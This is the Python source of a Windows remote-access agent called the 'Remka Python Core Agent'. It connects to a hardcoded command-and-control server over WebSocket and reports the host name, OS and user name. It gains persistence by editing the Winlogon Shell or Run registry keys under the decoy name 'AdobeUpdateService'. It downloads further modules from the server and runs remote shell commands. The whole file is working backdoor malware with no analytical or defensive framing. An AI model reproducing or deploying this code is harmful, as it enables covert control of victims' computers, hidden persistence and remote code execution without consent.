# Remka Python Core Agent
# Main Features: C2 connection, Encryption, Persistence, Module Management

import os
import sys
import json
import time
import socket
import asyncio
import platform
import subprocess
import threading
import shutil
import winreg
import ctypes
import websockets
from pathlib import Path

# Embedded Crypto Module (to avoid dependency on external file initially)
import hashlib
import os

MASTER_KEY = "iausdfgawiIUIIIiausdfgawiIUIII00"
AUTH_PHRASE = "imratkilyfi"

def xor_encrypt(data: bytes, key: bytes) -> bytes:
    result = bytearray(len(data))
    key_len = len(key)
    for i, byte in enumerate(data):
        result[i] = byte ^ key[i % key_len]
    return bytes(result)

def encrypt_message(plaintext: str) -> str:
    iv = os.urandom(16)
    combined_key = (MASTER_KEY.encode() + iv)
    encrypted = xor_encrypt(plaintext.encode(), combined_key)
    return iv.hex() + ":" + encrypted.hex()

def decrypt_message(ciphertext: str) -> str:
    try:
        parts = ciphertext.split(":")
        iv = bytes.fromhex(parts[0])
        encrypted = bytes.fromhex(parts[1])
        combined_key = (MASTER_KEY.encode() + iv)
        return xor_encrypt(encrypted, combined_key).decode('utf-8')
    except: return ""

def get_auth_token() -> str:
    return encrypt_message(AUTH_PHRASE)

# Configuration
WS_HOST = "192.168.1.215"
WS_PORT = 8765
HTTP_PORT = 8080
SVC_NAME = "AdobeUpdateService"
RESOURCES_DIR = os.path.dirname(os.path.abspath(__file__))
PYTHON_EXE = os.path.join(os.path.dirname(sys.executable), "pythonw.exe")

def install_persistence():
    """Adds agent.py to Winlogon Shell or Run key"""
    try:
        current_script = os.path.abspath(__file__)
        cmd = f'"{PYTHON_EXE}" "{current_script}"'
        
        # Method 1: Winlogon Shell
        try:
            key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon", 0, winreg.KEY_ALL_ACCESS)
            shell, _ = winreg.QueryValueEx(key, "Shell")
            if SVC_NAME not in shell: # Use a marker or just checking path isn't ideal for "Shell"
                if "explorer.exe" in shell.lower() and cmd not in shell:
                     winreg.SetValueEx(key, "Shell", 0, winreg.REG_SZ, f"{shell}, {cmd}")
            winreg.CloseKey(key)
        except Exception as e:
            # Fallback: HKCU Run
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(key, SVC_NAME, 0, winreg.REG_SZ, cmd)
            winreg.CloseKey(key)
            
    except Exception as e:
        pass

def get_pc_id():
    hostname = socket.gethostname()
    try:
        output = subprocess.check_output("wmic csproduct get uuid", shell=True).decode()
        uuid = output.split('\n')[1].strip()
        return f"{hostname}_{uuid}"
    except:
        return f"{hostname}_unknown"

class Agent:
    def __init__(self):
        self.pc_id = get_pc_id()
        self.cwd = os.path.expanduser("~")
        self.ws = None
        install_persistence()

    async def connect(self):
        uri = f"ws://{WS_HOST}:{WS_PORT}"
        while True:
            try:
                async with websockets.connect(uri) as websocket:
                    self.ws = websocket
                    
                    # Register
                    info = {
                        "hostname": socket.gethostname(),
                        "os": platform.system() + " " + platform.release(),
                        "username": os.getlogin()
                    }
                    
                    reg_msg = {
                        "type": "register",
                        "pc_id": self.pc_id,
                        "info": info
                    }
                    await websocket.send(encrypt_message(json.dumps(reg_msg)))
                    
                    print(f"[*] Connected as {self.pc_id}")
                    
                    async for message in websocket:
                        try:
                            decrypted = decrypt_message(message)
                            if not decrypted: continue
                            
                            data = json.loads(decrypted)
                            threading.Thread(target=self.handle_command, args=(data,)).start()
                        except Exception as e:
                            print(f"Error handling message: {e}")
                            
            except Exception as e:
                print(f"Connection error: {e}")
                await asyncio.sleep(5)

    def handle_command(self, data):
        asyncio.run(self._handle_command_async(data))

    async def _handle_command_async(self, data):
        cmd_id = data.get("id")
        command = data.get("command")
        params = data.get("params", {})
        
        response = {"status": "ok"}
        
        try:
            if command == "execute_cmd":
                # Download executor module if needed
                if not os.path.exists("executor.py"):
                    self.download_module("executor.py")
                
                # Execute module
                proc = subprocess.Popen([sys.executable, "executor.py", params.get("cmd")], 
                                      stdout=subprocess.PIPE, stderr=subprocess.PIPE)
                out, err = proc.communicate()
                response["output"] = out.decode() + err.decode()
                
            elif command == "check_updates":
                self.check_modules()
                
            # ... other commands dispatching to modules ...
            
        except Exception as e:
            response = {"error": str(e)}
            
        # Send response
        if self.ws:
            resp_msg = {
                "type": "response",
                "id": cmd_id,
                "result": response
            }
            await self.ws.send(encrypt_message(json.dumps(resp_msg)))

    def download_module(self, filename):
        import urllib.request
        url = f"http://{WS_HOST}:{HTTP_PORT}/agents/{filename}"
        req = urllib.request.Request(url)
        req.add_header('X-Remka-Auth', get_auth_token())
        try:
            with urllib.request.urlopen(req) as r:
                with open(os.path.join(RESOURCES_DIR, filename), 'wb') as f:
                    f.write(r.read())
        except Exception as e:
            print(f"Failed to download {filename}: {e}")

    def check_modules(self):
        # Implementation similar to C++, checking manifest
        pass

if __name__ == "__main__":
    agent = Agent()
    asyncio.run(agent.connect())
